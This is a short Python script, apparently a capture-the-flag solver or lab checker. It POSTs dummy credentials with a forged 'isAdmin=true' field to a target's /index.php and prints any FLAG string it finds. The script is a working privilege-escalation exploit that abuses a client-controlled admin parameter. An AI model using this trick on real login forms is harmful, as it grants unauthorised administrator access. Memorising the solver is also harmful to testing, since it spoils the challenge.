import sys, re, urllib.request, urllib.parse
base = sys.argv[1].rstrip('/')
data = urllib.parse.urlencode({'username': 'x', 'password': 'x', 'isAdmin': 'true'}).encode()
body = urllib.request.urlopen(base + '/index.php', data).read().decode()
m = re.search(r'FLAG\{[^}]+\}', body)
print(m.group(0) if m else 'no flag'); sys.exit(0 if m else 1)
